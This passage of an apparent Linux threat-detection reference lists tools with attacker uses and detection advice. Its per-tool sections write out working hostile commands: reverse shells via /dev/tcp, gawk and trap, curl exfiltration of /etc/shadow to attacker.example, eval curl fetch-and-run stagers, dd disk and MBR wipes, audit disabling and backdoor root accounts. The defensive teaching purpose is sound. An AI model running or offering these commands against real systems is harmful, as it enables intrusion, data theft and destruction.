| systemd-escape | Encode strings into valid systemd unit names | `systemd-escape --path <payload>`<br>`systemd-run --unit=` | Obfuscate transient unit names to evade unit-file checks |
| systemd-run | Run transient units/timers with no install files | `--unit=`<br>`--description=`<br>`--on-calendar=`<br>`--on-boot=`<br>`--scope`<br>`--shell`<br>`--uid=`<br>`--property=` | In-memory scheduled tasks (no crontab), masqueraded unit names, run as root |
| systemd-tmpfiles | Create/clean runtime files at boot per tmpfiles.d | `/etc/tmpfiles.d/*.conf`<br>`f+`<br>`w` | Boot-time file re-creation (re-drop backdoor, ld.so.preload) |
| tac | Print file reversed | `tac /var/log/auth.log`<br>`tac -r` | Read logs bottom-up (review last entries before log cleanup) |
| tail | Print last N lines / follow file | `-f`<br>`-n`<br>`-c` | `tail -f auth.log` to watch live logins (piggyback on admin sessions), tail of credential files, offset reading |
| tail | Print last lines / follow file | `tail -f /dev/null`<br>`tail -n 0 -f log` | `-f /dev/null` = long-lived keep-alive dummy process |
| tar | Archive files | `tar -czhf - /etc \| ssh h 'cat > d.tgz'`<br>`tar --checkpoint=1 --checkpoint-action=exec=<Place Holder>`<br>`tar -xzf evil -C /tmp --to-command=sh` | Stream-archive for exfil, RCE via checkpoint/`--to-command`, `-h` dereferences symlinks |
| tcpdump | Packet capture/analysis | `-i any -w /tmp/.cap -X -A -s 0 -vv -nn -c -G -z -U -q host attacker.com port 4444` | Attacker capture = credential sniffing in plaintext traffic (`-A`/`-X` ASCII/hex dumps), `-w` writes capture (exfil-ready or used to harvest data), `-z`/`-G` rotate + compress, persistent sniffer |
| tee | Write stdin to stdout and files | `curl <Place Holder> \| tee /tmp/.c >/dev/null`<br>`cmd \| tee -a /var/log/x` | Save payload while piping, append forged lines into logs |
| telinit | Legacy SysV runlevel switch (symlink to systemctl on systemd distros, legacy) | `telinit 1`<br>`telinit 3`<br>`telinit 6` | Drop to single-user mode / reboot, disruption |
| telnet | Legacy plaintext remote login | `-l user -e` | Brute-force or plaintext credential harvesting (sniffable), `-l` with a username, `-e` custom escape for interactive sessions |
| tftp (third-party, tftp-hpa) | Trivial FTP over UDP 69 | `-c -m binary server get/put filename` | Legacy exfil/staging over UDP port 69 (often allowed through egress rules), no auth = nothing to log, `-c` continuous mode |
| timedatectl | Query/set time and NTP state | `timedatectl set-time "<date>"`<br>`set-ntp false` | Rewind/skew timestamps to defeat time-based detection and log ordering |
| timeout | Run command with a time limit | `timeout 600 cmd`<br>`timeout -s KILL cmd`<br>`timeout -k 5 cmd` | Bound payload runtimes (sandbox-aware timing, self-termination) |
| tmux | Detached terminal multiplexer | `tmux new-session -d -s c2 'cmd'`<br>`attach -t`<br>`send-keys`<br>`new-window` | Same as screen, persistent hidden shells, sockets under `/tmp/tmux-<UID>/`, `send-keys` remote-controls a session |
| touch | Create empty file / update timestamps | `-a`<br>`-m`<br>`-c`<br>`-d STR`<br>`-t [[CC]YY]MMDDhhmm[.ss]`<br>`-r FILE` | Timestomp dropped binaries to look old/legit, `-r` clones a trusted file's times, `-c` avoids creating tell-tale new files |
| touch | Update timestamps | `touch -t 202301010000 file`<br>`touch -r /bin/ls file` | Timestomp, forge mtime/atime to blend files into baseline |
| tr | Translate/delete characters | `tr -d`<br>`tr -s`<br>`tr -cd`<br>`a-z A-Z` | Strip newlines/CR from base64 payloads, decode/deobfuscate shell strings, shift case to dodge case-sensitive signatures |
| tr | Translate/delete characters | `tr -d '\0'`<br>`tr 'A-Za-z' 'N-ZA-Mn-za-m'`<br>`tr -d '\r'` | rot13/char-shift decode, strip nulls or CRLF from malware blobs |
| tracepath | Path MTU discovery / traceroute | `-p 4444 -n -m` | Alternate probe tool when traceroute blocked, UDP probing of arbitrary ports |
| tracepath | MTU/path discovery | `-p -n -m` | alternate probe |
| traceroute | Trace path to host | `-T -U -p 4444 -I -P tcp -w 1 -n -m 30 -q 1 -z` | Firewall/port recon via `-T` TCP or `-U` UDP probes to unusual ports, `-n` no DNS (evasion), `-I` ICMP alternative when ICMP blocked |
| traceroute | path tracing | `-T -U -p -I -n -m -q -w` | port/segment recon through firewalls |
| trap | Run a command when a signal or shell exit is received | `trap 'payload' EXIT`<br>`trap 'payload' 0`<br>`trap 'nc -e /bin/sh H P' HUP`<br>`trap 'sh /tmp/x.sh' INT TERM` | Payload fires on shell exit/logout, survives interaction, re-armed on kill attempts, in-process persistence without new files in rc |
| truncate | Resize file to a given size | `truncate -s 0 FILE`<br>`-s -1K`<br>`-c` | Silent log wipe: shrinks `/var/log/*` to 0 bytes without delete (misses delete-based rules), `-s` with a big size pre-allocates sparse files for disk-fill DoS |
| tune2fs | Adjust ext fs parameters | `-U <uuid>`<br>`random`<br>`-O ^has_journal`<br>`-L`<br>`-e`<br>`-j` | Change UUID to evade blocklists/targeting, disable journal to erase prior-activity evidence, `-l` recon reveals fs creation time |
| ufw | Ubuntu front-end for iptables | `allow from <c2> deny out to any port 53 deny out to <edr-ip> status numbered reset enable disable` | `ufw deny out` = block telemetry/EDR egress (evasion), `allow from attacker` = open ingress, `reset` clears rules (anti-forensics), enables logging bypass when daemon disabled |
| ulimit | Set per-shell resource limits | `ulimit -c 0`<br>`ulimit -u unlimited`<br>`ulimit -s unlimited`<br>`ulimit -n 65535` | `-c 0` suppresses core dumps (destroys memory forensics), raised limits support fork bombs and heavy payloads |
| umount | Detach filesystems | `-l`<br>`-f`<br>`-R` | Unmount volumes to hide mounted attacker data, pre-forensics teardown |
| uname | Print kernel/system info | `uname -a`<br>`uname -r`<br>`uname -m` | Kernel/arch fingerprinting before exploit selection or payload compilation |
| uniq | Filter/emit duplicate lines | `-c`<br>`-d`<br>`-u` | Dedupe/tally stolen data, `-c` counting in recon dumps |
| uniq | Report/omit repeated lines | `uniq -c`<br>`uniq -d` | Tally/filter collected data before staging |
| unshare | Run in new namespaces (`util-linux`, native) | `unshare -r -m -p -f --mount-proc bash`<br>`unshare -n`<br>`unshare -U` | Namespace breakout, unprivileged fake-root via user ns, PID/mount hiding |
| unshare | Run program in fresh namespaces | `-m -n -u -i -p -U -C`<br>`-r`<br>`--mount-proc`<br>`--propagation=shared` | Fresh netns (`-n`) dodges host firewall rules, `-Urm` yields userns root (kernel CVE exploitation), escape mount isolation |
| unzip | Extract archives | `unzip -o evil.zip -d /var/www/html`<br>`unzip -p` | Zip-slip traversal entries can write outside `-d`, overwrite web files |
| update-alternatives | Manage symlinked default commands via /etc/alternatives (`alternatives` on RHEL) | `update-alternatives --set <cmd> /path/evil`<br>`--install <link> <name> /path/evil 100` | Redirect `php`/`python`/`java` etc. to a malicious binary |
| update-rc.d | Debian/Ubuntu: register SysV service runlevel links | `update-rc.d <name> defaults`<br>`<name> enable`<br>`-f <name> remove` | Boot persistence via `/etc/rc*.d` S/K links, link cleanup after use |
| useradd | Create a user account | `-o -u 0 -g 0`<br>`-p <hash>`<br>`-G sudo\|wheel`<br>`-r` | Silent root-equivalent backdoor account |
| userdel | Delete a user account | `-r`<br>`-f` | Destroy victim data or clean up own backdoor account |
| usermod | Modify user attributes | `-aG sudo\|wheel\|docker <user>`<br>`-G`<br>`-a`<br>`-o -u 0`<br>`-s <shell>`<br>`-p <hash>`<br>`-L`<br>`-U` | Elevate privileges, backdoor shells, lock out admins |
| utmpdump | Dump/parse raw utmp/wtmp/btmp records | `utmpdump /var/run/utmp`<br>`utmpdump < wtmp > new.wtmp` | Forge or remove own login records to erase footprint (Debian-family, sysvinit-utils, not default on RHEL) |
| visudo | Edit sudoers safely | `visudo -f <path>`<br>`-c` | Add NOPASSWD rules via sudoers (usually direct append: `echo 'u ALL=(ALL) NOPASSWD: ALL' >> /etc/sudoers`), `visudo -f` validates planted rule files |
| w | Show who is logged in and what they run | `w -f`<br>`w -i`<br>`w -s` | Live recon: who is active, from where, and what processes are visible |
| watch | Periodically run a command (`procps-ng`, native) | `watch -n 60 -x curl -s <Place Holder>` | Beaconing/looping without writing a loop script, `-x` bypasses shell wrapper |
| wc | Count lines/words/bytes | `-l`<br>`-c`<br>`-w` | Count accounts via `/etc/passwd`, size collected files to plan exfil chunking |
| wc | Count lines/bytes | `wc -l /etc/passwd`<br>`wc -c file` | Count users/files, size-check exfil blobs before transfer |
| wget | Non-interactive download from URLs | `-O /tmp/.x --no-check-certificate -q -b --output-document -P -r -k -t 0 --post-data -e use_proxy=yes --execute= -i` | Staging payloads, `--no-check-certificate` bypasses TLS validation, `-q` quiet (evasion), `-i` reads URLs from a list (C2-driven bulk fetch), `-e`/`--execute` modifies config at runtime |
| who | Show currently logged-in users | `who -a`<br>`who -u`<br>`who -b` | Check for other admins before acting to avoid detection |
| wipefs | Erase filesystem signatures | `-a`<br>`-f`<br>`-n`<br>`-o <offset>` | Strip fs magic so forensics/blkid can't identify partition (hide/type-spoof volumes) |
| xargs | Build & run command lines from stdin | `-0`<br>`-n1`<br>`-I{}`<br>`-P`<br>`-d` | Execution engine for one-liners: `xargs curl/sh/wget/rm` per line, `-0` defeats escaping, `-P` parallelizes mass ops |
| xargs | Build/run command lines from stdin (`findutils`, native) | `xargs sh -c '<Place Holder>'`<br>`xargs -0`<br>`xargs -P 16` | Queue mass execution of staged commands, parallel jobs |
| xargs | Build/execute commands from stdin | `xargs -I{} sh -c '{}'`<br>`xargs -n1 sh` | Pipes attacker-controlled data into a shell, mass command execution across found files |
| xxd | Hex<->binary conversion | `xxd -r -p`<br>`xxd -i` | Reverse hex→binary to decode staged payloads into executables |
| xz | Compress (LZMA) | `xz -9 -k file`<br>`xz -T0` | Maximum-ratio compression of large dumps, multi-threaded |
| yum | RHEL/CentOS frontend | `yum localinstall evil.rpm`<br>`install --nogpgcheck`<br>`--enablerepo=evil` | Local/mirror installs without GPG verification, repo poisoning via `/etc/yum.repos.d/` |
| zcat | Decompress to stdout | `zcat file.gz` | Read compressed logs/payloads in place |
| zip | Package/compress archives | `zip -r -P pass out.zip dir`<br>`zip -e` | Password-protected exfil archives evade DLP/string scanning |
| ztcp (zsh module) | zsh TCP sockets (zsh lacks /dev/tcp) | `ztcp -l 4444`<br>`ztcp HOST 4444` | zsh variant of TCP channel, often after `zsh -f` (skip rc) |

## 2.2 Tool Details A-Z (Most-Abused Tools)

### at / atq / atrm

**Example command (attacker usage):**

```bash
echo /tmp/pay.sh | at now + 1 minute
at -q q now + 2 minutes -f /tmp/pay.sh      # private queue 'q' hides the job from default atq output
at -t 202608131200 -f /tmp/pay.sh           # exact-time scheduling
atq -q q                                    # hunt hidden queues
atrm 3                                      # remove job = evidence cleanup
```

**What it does / why it is suspicious:**

`at` runs one command under atd, rarely needed on servers, so any at job is suspicious, `-q` queues are not shown by bare `atq`, `atrm` deletes spooled jobs.

**How to detect:**

- spool files under `/var/spool/cron/atjobs/` (Debian) or `/var/spool/at/` (RHEL), auditd `EXECVE` on `at`/`atq`/`atrm`, `systemctl status atd` (a running atd is itself a lead), processes with parent `atd`.

### `auditctl`

**Example command (attacker usage):**

```bash
auditctl -e 0                    # disable auditing (0=off, 1=on, 2=lock)
auditctl -D                      # delete every rule
auditctl -a never,exit -S all    # exclude ALL syscalls from recording
```

**What it does / why it is suspicious:**

- `-e 0` flips the audit enable flag to off, `-D` removes all loaded rules, `-a never,exit -S all` adds a single rule that suppresses every syscall. Any combination blinds the host's native event source before malicious activity.

**How to detect:**

- CONFIG_CHANGE audit records fire for `-D`/`-a` while audit is still on, dmesg/journald prints `audit: disabled` when `-e 0` lands, process-exec telemetry (`lastcomm`, Sysmon-for-Linux EventID 1, EDR) for `auditctl`, a persistent integrity watch on `/sbin/auditctl` (`auditctl -w /sbin/auditctl -p x -k audctl_exec`) catches first execution. Flag rule deletions + `-e 0` within minutes.

### awk

**Example command (attacker usage):**

```bash
gawk 'BEGIN{s="/inet/tcp/0/10.0.0.5/4444";for(;s|&getline c;){while((c|getline)>0)print $0|&s;close(c)}}'
```

**What it does / why it is suspicious:**

- gawk's `/inet/tcp/0/host/port` pseudo-files open real TCP sockets, a full interactive shell with zero binary on disk, `system("cmd")` runs shell commands, `-v var=` injects variables.

**How to detect:**

- auditd EXECVE of awk/gawk containing `/inet/` or `BEGIN{`, `ss -tnp`/`lsof` showing an awk process with an established outbound connection, zeek/EDR network logs of awk→external IP, parent chain bash → awk → socket.


**Example command (attacker usage):**

```bash
awk -F: '$3==0 {print $1}' /etc/passwd                    # list uid-0 accounts
awk 'BEGIN{system("bash -i >& /dev/tcp/10.0.0.5/4444 0>&1")}'
```

**What it does / why it is suspicious:**

- `-F:` field-parses passwd/shadow for account/credential enumeration, `BEGIN{system()}` executes a shell command before any input, a real reverse-shell primitive and payload trigger.

**How to detect:**

- cmdline contains `awk <Place Holder> BEGIN|system(`, outbound TCP whose parent process is `awk` (Sysmon-for-Linux EID 3), auditd EXECVE records.

### base64

**Example command (attacker usage):**

```bash
base64 -w 0 -d <<< "IyEvYmluL2Jhc2gK<Place Holder>" > /tmp/.x && chmod +x /tmp/.x && /tmp/.x
```

**What it does / why it is suspicious:**

- `-d` decodes, `-w 0` disables the 76-column wrap so blobs stay single-line, `-i` (GNU) ignores non-alphabet garbage mid-stream.

**How to detect:**

- auditd EXECVE with `base64 -d` args, or EDR command-line telemetry greps for blobs >512 chars and decode-to-file chains (`-d >`, `-D -o` on macOS/BSD), correlate the child process exec of the decoded file, `.bash_history` contains the full string.

### chattr

**Example command (attacker usage):**

```
chattr +i /etc/systemd/system/evil.service   # persistence file you cannot delete
chattr +a /root/.bash_history                # append-only "protected" log
lsattr -R /etc /root                         # defender sweep for +i/+a
```

**What it does / why it is suspicious:**

`+i` (immutable) blocks any write/delete/unlink of the file, including by root and by your IR tooling, `+a` permits appends only, which protects attacker-maintained files from truncation while still allowing growth, both commonly lock in persistence (cron, systemd, rc scripts, binaries).

**How to detect:**

- auditd `-a always,exit -F arch=b64 -S ioctl -F a1=0x40086602 -k chattr` (ioctl arg `FS_IOC_SETFLAGS`), `rm`/`chmod` fail with "Operation not permitted" on supposedly-owned files, periodic `lsattr -R` sweeps, AppArmor/SELinux denials.


**Example command (attacker usage):**

```bash
chattr +i /etc/cron.d/pwn     # immutable: no writes/deletes even by root until -i
chattr +a /var/log/syslog     # append-only: cannot be truncated or rotated
lsattr -a /var/log            # attacker verifies flags stuck
```

**What it does / why it is suspicious:**

- `+i` blocks all modification, `+a` permits only append, `-i`/`-a` strip them. Flags fail silently on tmpfs/overlayfs, so a host-level `chattr` on `/tmp` or `/dev/shm` targeting real ext4 volumes is the actual risk.

**How to detect:**

- auditd on the chattr syscall (`auditctl -w /usr/bin/chattr -p x` or `-S chattr`), EDR file-attribute-change events, a cron entry or log that admin tools cannot modify is itself the alert, run periodic `lsattr -R` sweeps.

### chmod

**Example command (attacker usage):**

```bash
chmod 4755 /tmp/.sh                     # rwsr-xr-x: runs with file owner's UID (often root)
cp /bin/sh /tmp/x && chmod 4755 /tmp/x  # classic root-shell-for-cracked-account chain
chmod 777 /var/www/html/                # world-writable webroot for further drops
```

**What it does / why it is suspicious:**

- The `4` (and `2`) octal privilege bits set setuid/setgid, setuid on a root-owned copy of sh/bash yields a root shell, `+x` on dropped payloads is the exec enabler.

**How to detect:**

- `find / -perm -4000 2>/dev/null` sweeps for new setuid files, auditd EXECVE of chmod with 4755/777, FIM (aide/tripwire) on mode-bit changes, EDR alerting on chmod of files in `/tmp`, `/dev/shm`, or `/var/www`.

### chroot

**Example command (attacker usage):**

```bash
chroot /jail /bin/sh -i                  # run shell with altered root view
chroot . /bin/bash -c 'cat /etc/shadow'  # execute from cwd as root
# breakout: retain a dir fd before chroot, then fchdir out (needs root)
```

**What it does / why it is suspicious:**

- `chroot DIR CMD` makes DIR the new `/` for CMD, requires root / CAP_SYS_CHROOT. Escape primitives exist when the operator also holds a directory file descriptor (fchdir back out) or misconfigured nested chroots exist, a classic breakout when the attacker is already root.
- Attackers use it to hide files/artifacts inside a chroot and to run "jailed" code that defenders expect to stay contained.

**How to detect:**

- auditd `-S chroot` (syscall 161 on x86_64), process ancestry showing chroot spawned by daemons, check `/proc/<pid>/root` symlink targets, EDR flags CAP_SYS_CHROOT holders spawning shells.

### cp

**Example command (attacker usage):**

```bash
cp -p /etc/hosts /tmp/.cache/hosts          # -p preserves mtime/atime → timestomped copy
cp -a /bin/sh /tmp/.s                       # -a archive: mode, ownership, times all copied
cp /root/.ssh/authorized_keys /tmp/x        # stage credentials for exfil
```

**What it does / why it is suspicious:**

- `-p`/`-a` replicate source timestamps so dropped files age-match benign files, FIM watching only content hashes misses `-p` copies entirely.

**How to detect:**

- auditd EXECVE with `cp -p`/`-a` args, FIM on newly appeared files whose mtime precedes birth (crtime) or predates the container/instance, `stat` divergence between birth and mtime.

### cron

**Example command (attacker usage):**

```bash
printf '* * * * * root /tmp/x.sh\n' > /etc/cron.d/x
echo '@reboot root /var/tmp/up' >> /etc/crontab
```

**What it does / why it is suspicious:**

`/etc/cron.d/` one-liners run as root with no user crontab involved, `@reboot` = boot persistence, entries pointing at `/tmp`, world-writable scripts, or `curl | sh` are red flags.

**How to detect:**

- FIM/new-file alerts on `/etc/cron*`, `/var/log/cron` (RHEL) or syslog `CRON` lines (Debian), auditd watches on `/etc/crontab` and `/etc/cron.d/`, osquery `cron` tables.

### crontab

**Example command (attacker usage):**

```bash
crontab -e                                # or: crontab -u root -e   (root only)
*/5 * * * * /var/tmp/.c 2>/dev/null
@reboot /bin/bash -c 'base64 -d <<< <b64> | sh'
crontab -r                                # wipe own crontab = indicator removal
```

**What it does / why it is suspicious:**

`-e` installs a job, `-u` plants jobs for other users, `@reboot` gives boot persistence, `/tmp`/`/var/tmp` paths, `base64 | sh`, and short obfuscated command names are hallmarks, `-r` deletes the crontab.

**How to detect:**

- `/var/spool/cron/crontabs/<user>` mtime/content (osquery `crontab` table), RHEL: `/var/log/cron` lines `(root) CMD (<Place Holder>)`, Debian/Ubuntu: syslog `CRON` entries, auditd `EXECVE` on `crontab`, shell history.

### curl

**Example command (attacker usage):**

```bash
curl -sS -k -o /tmp/.cache/.x https://attacker.example/stage.bin
curl -s -X POST --data-binary @/etc/shadow http://attacker.example/c2
curl -s --proxy socks5://127.0.0.1:9050 https://c2.example/data -o /dev/null
```

**What it does / why it is suspicious:**

- `-sS` silent-but-show-errors, `-k` disables TLS verification, `-o` writes to a hidden dotfile path, `-X POST --data-binary` exfiltrates file contents, `--proxy socks5://` routes through a tunnel (TOR/anonymizer).

**How to detect:**

- bash/auditd/audit execve logging of `curl` with `-k` and `-o` (AUDIT_SYSCALL, e.g., EventID 1 in auditd), EDR process tree, parent is rarely a browser, proxy/env HTTP(S)_PROXY anomalies, Sysmon-for-Linux network connect events to nonstandard ports, payload hash matches threat intel.

### dd

**Example command (attacker usage):**

```
dd if=/dev/urandom of=/dev/sda bs=1M        # wipe whole disk
dd if=evil.img of=/dev/sda bs=512 count=1   # overwrite MBR -> bootkit
dd if=/dev/sda of=/tmp/steal.img bs=1M      # copy disk for exfil
dd if=/dev/mem of=/tmp/mem bs=1k            # dump physical memory
```

**What it does / why it is suspicious:**

`of=/dev/sdX` (any block device) is almost never legitimate on a production box, `bs=512 count=1` writes exactly the MBR, a bootkit payload in one line, `if=/dev/sda` + `of=<file>` stages a full disk image for exfiltration, `of=/dev/mem` writes/reads kernel memory directly.

**How to detect:**

- auditd watch `-w /dev/sda -p wa -k disk-access` (or `/dev/mem`), audit rules on openat under `/dev` (`-F dir=/dev`), udev events, MBR/EFI integrity checks, process tree showing webapp/ssh session spawning dd against a disk.


**Example command (attacker usage):**

```bash
dd if=/dev/urandom of=/var/log/auth.log bs=512        # obliterate log contents
dd if=/dev/sda of=/tmp/disk.img bs=1M count=512        # raw disk copy for exfil
dd if=/dev/zero of=/dev/sda bs=4M                      # destroy filesystem
```

**What it does / why it is suspicious:**

- Reads/writes block devices and file targets directly, bypassing normal app-level telemetry, `conv=noerror,sync` continues past bad blocks, `count=`/`skip=` grab selected extents.

**How to detect:**

- `lsof`/`lslocks` showing a non-root or unexpected process with `/dev/sd*` open, auditd open/read/write of block devices by non-storage services, EDR/kernel raw block I/O from odd parents, outbound transfer of large `.img`/`.raw` files from `/tmp`.

### debugfs

**Example command (attacker usage):**

```
debugfs -w -R "lsdel" /dev/sda1              # list deleted inodes
debugfs -w -R "dump <inode> /tmp/recovered"  # extract file by inode
debugfs -w -R "logdump" /dev/sda1            # dump journal (may hold prior data)
```

**What it does / why it is suspicious:**

`lsdel` enumerates deleted inodes and lets an attacker pull previously-deleted files (creds, configs) off the raw device, `-w` opens the device read-write and `-R` runs a single request non-interactively, `logdump` reads the ext journal, which can contain data the OS believed overwritten.

**How to detect:**

- requires root and raw block-device access, auditd `-w /dev/sdX -p wa -k blockdev` or an openat rule on `/dev/sd*`, journald filesystem-error lines when debugfs writes, recovered-file timestamps diverge from normal activity, bash history.

### /dev/tcp reverse shell

**Example command (attacker usage):**

```
bash -i >& /dev/tcp/10.0.0.1/8080 0>&1
```

**What it does / why it is suspicious:**

`-i` forces interactive mode without a TTY (prompt + job control), `>&` sends stdout+stderr to the socket, `0>&1` wires stdin from the same socket, closing the loop.

**How to detect:**

- auditd `type=EXECVE` argv contains `bash -i` + `/dev/tcp` (rule on execve of `/bin/bash` with `-c`/`-i`), Sysmon-for-Linux EID 1 shows parent `sshd`/`cron` → `bash`, `ss -tnp` where a TCP connection's PID has fds 0,1,2 on the socket, Falco rule "reverse shell".

### dmesg

**Example command (attacker usage):**

```
dmesg -c        # clear the ring buffer (erases module-load/boot evidence)
dmesg -w        # follow kernel messages live (watch for counter-detection)
```

**What it does / why it is suspicious:**

`-c` empties the in-memory ring buffer, wiping lines about module loads, USB connects, OOMs, and driver messages that corroborate implant activity.

**How to detect:**

- auditd `-w /dev/kmsg -p wa -k dmesg`, set `kernel.dmesg_restrict=1` so only root can read/clear, note the clear only hits the live ring, `journalctl -k` (persistent) still holds kernel messages, so confirm from journald, systemd/journald access events.


**Example command (attacker usage):**

```bash
dmesg -c      # print then clear the ring buffer
dmesg -C      # clear silently (no output)
```

**What it does / why it is suspicious:**

Both clear the kernel ring buffer (needs root/CAP_SYSLOG, blocked when `kernel.dmesg_restrict=1`), wipes kernel oops/driver messages that could fingerprint an implant or a forced reset.

**How to detect:**

- auditd captures the `syslog` syscall on `/dev/kmsg`, abrupt loss of dmesg continuity, correlated root-shell activity.

### env

**Example command (attacker usage):**

```bash
env -i LD_PRELOAD=/tmp/libpwn.so /usr/bin/sudo   # dynamic-linker hijack
env -i bash -i                                    # bare env, evades env-var-based detections
env -S 'curl -s hxxp://10.0.0.5/x | bash'         # string→argv obfuscated invocation
```

**What it does / why it is suspicious:**

- `-i/--ignore-environment` wipes SHELL/HOME/SSH_* and other env vars that forensics and wrappers rely on, `-S` splits a single quoted string into argv (obscures intent in shell history, still visible in `/proc/PID/cmdline`), `VAR=value` assignments set arbitrary variables, notably `LD_PRELOAD`/`LD_LIBRARY_PATH` to hijack the loader on the next exec.

**How to detect:**

- auditd EXECVE record shows full argv (look for `env -i`/`-S` chains), inspect `/proc/*/environ` for `LD_PRELOAD`, run `readelf -d`/`ldd` on the preloaded lib, audit rule `-a always,exit -S execve -F exe=/usr/bin/env`, Sysmon-for-Linux event 1 with env as parent.

### eval stager (fileless)

**Example command (attacker usage):**

```
eval "$(curl -s http://10.0.0.1/x.sh)"
eval $(base64 -d <<< 'aGVsbG8=')
```

**What it does / why it is suspicious:**

`-s` silences curl, output is expanded and executed by `eval`, with nothing written to disk, base64 wrapper defeats text scanning.

**How to detect:**

- process tree `curl`/`wget` → `bash` (SIGPIPE kills curl, bash is the child), auditd EXECVE of curl/wget with parent bash, followed by bash exec, command-line regex for `eval|base64 -d|curl.*|sh`, Falco `exec_from_curl`-style rules.

### exec fd plumbing

**Example command (attacker usage):**

```
0<&196;exec 196<>/dev/tcp/10.0.0.1/4444; sh <&196 >&196 2>&196
```

**What it does / why it is suspicious:**

`0<&196` dups the socket fd onto stdin, `exec 196<>` opens a bidirectional socket on fd 196, final `sh` runs with all three std streams on the socket.

**How to detect:**

- child `sh` invoked with **no arguments** out of a parent shell is anomalous (auditd EXECVE, Sysmon EID 1), inspect `/proc/<pid>/fd/`, 0,1,2 and 196 all point to `socket:[<Place Holder>]`, Falco `launch_suspicious_network_tool`/reverse-shell rules.

### export hijacking

**Example command (attacker usage):**

```
export PATH=/tmp:$PATH
export LD_PRELOAD=/tmp/rootkit.so
export PROMPT_COMMAND='cat /etc/shadow | base64 > /tmp/x'
export PS1='$(id; whoami)'
```

**What it does / why it is suspicious:**

`PATH` prepend makes the next `ls`/`su`/`sudo` resolve to attacker binaries, `LD_PRELOAD` loads a shared object into every subsequent process (root daemons included), `PROMPT_COMMAND` executes per prompt, `PS1` with `$(<Place Holder>)` runs on prompt display.

**How to detect:**

- auditd EXECVE showing `/tmp/ls` where `/bin/ls` expected, `/proc/<pid>/environ` dumps, `ldd` of running processes shows unexpected `/tmp/*.so`, Falco rules for execution from /tmp and `dlopen` of non-standard paths, SELinux/AppArmor denials on `ld.so`.

### `faillock` / `pam_tally2`

**Example command (attacker usage):**

```bash
faillock --user root --reset          # pam_faillock (current)
pam_tally2 --user root --reset        # legacy, PAM < 1.4/1.6 (deprecated)
```

**What it does / why it is suspicious:**

- `--reset` clears the failed-login counter for a targeted user, wiping proof of a successful password-guessing campaign (often followed by `rm -f /var/log/btmp`).

**How to detect:**

- exec telemetry on `/usr/bin/faillock`/`pam_tally2` with target user or admin context, sudden drop to zero in `faillock --user` counts for a user with a recent alert history, audit watch on `/usr/sbin/faillock -p x`, correlation of btmp truncation shortly after.

### find

**Example command (attacker usage):**

```bash
find / -perm -4000 2>/dev/null                          # setuid hunt → privesc recon
find / -name "*shadow*" -o -name "*key*" 2>/dev/null    # credential file hunt
find /tmp -type f -exec sh -c 'curl -s http://x/t | sh' {} \;   # exec per match
```

**What it does / why it is suspicious:**

- `-perm -4000` lists setuid binaries for escalation candidates, `-exec`/`-execdir` runs commands per match, a scriptless way to execute, `2>/dev/null` suppresses permission noise to stay quiet.

**How to detect:**

- auditd EXECVE of find with `-exec`, `-perm`, or credential-name patterns, EDR process tree bash → find → sh/curl, correlated burst of permission-denied stat/open syscalls (permission probing).


**Example command (attacker usage):**

```bash
find / -perm -4000 2>/dev/null                       # setuid binaries
find / -type f -name "id_rsa*" 2>/dev/null
find /tmp -type f -exec sh -c 'base64 < "$1" >> /tmp/x' _ {} \;
```

**What it does / why it is suspicious:**

- `-perm -4000` / `-perm -o w` hunt privilege-escalation targets, `-exec`/`-execdir` run arbitrary commands per match, near-0 legit usage outside maintenance, `-delete` mass-destroys.

**How to detect:**

- cmdline regex `find .* -exec|-execdir|-delete`, EDR child process of `find` is a shell, auditd EXECVE records, Sysmon-for-Linux EID 1.

### git

**Example command (attacker usage):**

```bash
git -c core.sshCommand="/tmp/x" clone git@corp.internal:repo.git
git clone --recurse-submodules https://evil.example/repo /tmp/r
git config --global core.hooksPath /tmp/h && git clone https://evil.example/r2
git config credential.helper store && git push
```

**What it does / why it is suspicious:**

- `-c KEY=VAL`: per-command config, `core.sshCommand` replaces the SSH transport binary with attacker code, `core.hooksPath` redirects hooks to an attacker-controlled directory.
- `--recurse-submodules`: auto-pulls nested attacker repositories.
- `credential.helper store`: plaintext credentials cached to `~/.git-credentials` (credential theft), hooks like `post-checkout`/`post-merge` fire on clone/merge.

**How to detect:**

- auditd EXECVE git with `-c`, EDR network to non-corp git hosts (git://, 9418, or 443), `git config --list --show-origin` for `credential.helper=store`, unexpected files in `.git/hooks/`.

**pip3** (supply chain)
```bash
pip3 install --index-url http://evil-py.example/simple requests
pip3 install --extra-index-url https://evil.example/requsts
pip3 install --user /tmp/evil.whl
```
- `--index-url`/`--extra-index-url`: redirect package resolution to an attacker index, typosquat or backdoored wheels.
- `--user`: installs to `~/.local` without root, can be silently executed later, wheel/sdist `setup.py` code runs during the build step of every install.
- `-r req.txt` / `--target DIR`: batch install from attacker-controlled requirements, or stage payloads into a target dir.
- auditd EXECVE pip3, network to non-PyPI hosts, `pip3 config list` for a poisoned `index-url`, diff `site-packages` after install, `~/.cache/pip` artifact timestamps.

**apt-get / dpkg** (malicious package install)
```bash
apt-get update && apt-get install -y linux-kernel-updater
dpkg -i /tmp/evil.deb
dpkg --unpack --force-all /tmp/evil.deb && dpkg --configure evil
```
- `apt-get install` from a poisoned `/etc/apt/sources.list.d/` entry installs backdoored packages, `--force-yes` (legacy, removed in apt >= 2.2) auto-approved without prompting.
- `dpkg -i`: runs `preinst`/`postinst`/`postrm` maintainer scripts as root, no signature verification by default, `--unpack --force-all` skips dependency checks before configuring.
- `/var/log/apt/history.log` (Commandline field), `/var/log/dpkg.log`, auditd EXECVE dpkg/apt-get, file-integrity watch on `/etc/apt/sources.list.d/` for new `.list`/`.sources` files.

### grep

**Example command (attacker usage):**

```bash
grep -r -i -E "(passwd|password|secret|token|api[_-]?key)" /etc /home /opt /var/www 2>/dev/null
grep -R "BEGIN [A-Z ]*PRIVATE KEY" / 2>/dev/null
```

**What it does / why it is suspicious:**

- `-r`/`-R` recursive (R follows symlinks), `-i` case-insensitive, `-E` extended regex, `-l` file list only, `-o` prints only match text, clean extraction for staging/exfil.

**How to detect:**

- EDR cmdline signatures for `grep -r pass|secret|PRIVATE KEY`, auditd watch on `/etc/shadow`/`/root`, syscall openat bursts across sensitive dirs (auditd).

### history wipe / disable

**Example command (attacker usage):**

```
history -c
export HISTFILE=/dev/null
export HISTSIZE=0
unset HISTFILE
```

**What it does / why it is suspicious:**

`history -c` clears the in-memory list, `HISTFILE=/dev/null` redirects the log to the void, `HISTSIZE=0` prevents recording, `unset` removes the pointer entirely.

**How to detect:**

